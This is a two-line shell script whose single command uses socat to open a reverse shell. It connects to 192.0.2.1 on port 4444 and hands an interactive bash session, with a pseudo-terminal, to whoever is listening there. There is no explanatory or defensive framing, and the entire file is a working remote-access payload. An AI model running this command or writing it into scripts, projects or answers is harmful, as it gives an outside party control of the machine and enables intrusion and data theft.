#!/bin/sh
socat TCP:192.0.2.1:4444 EXEC:/usr/bin/bash,pty,stderr,setsid,sigint,sane
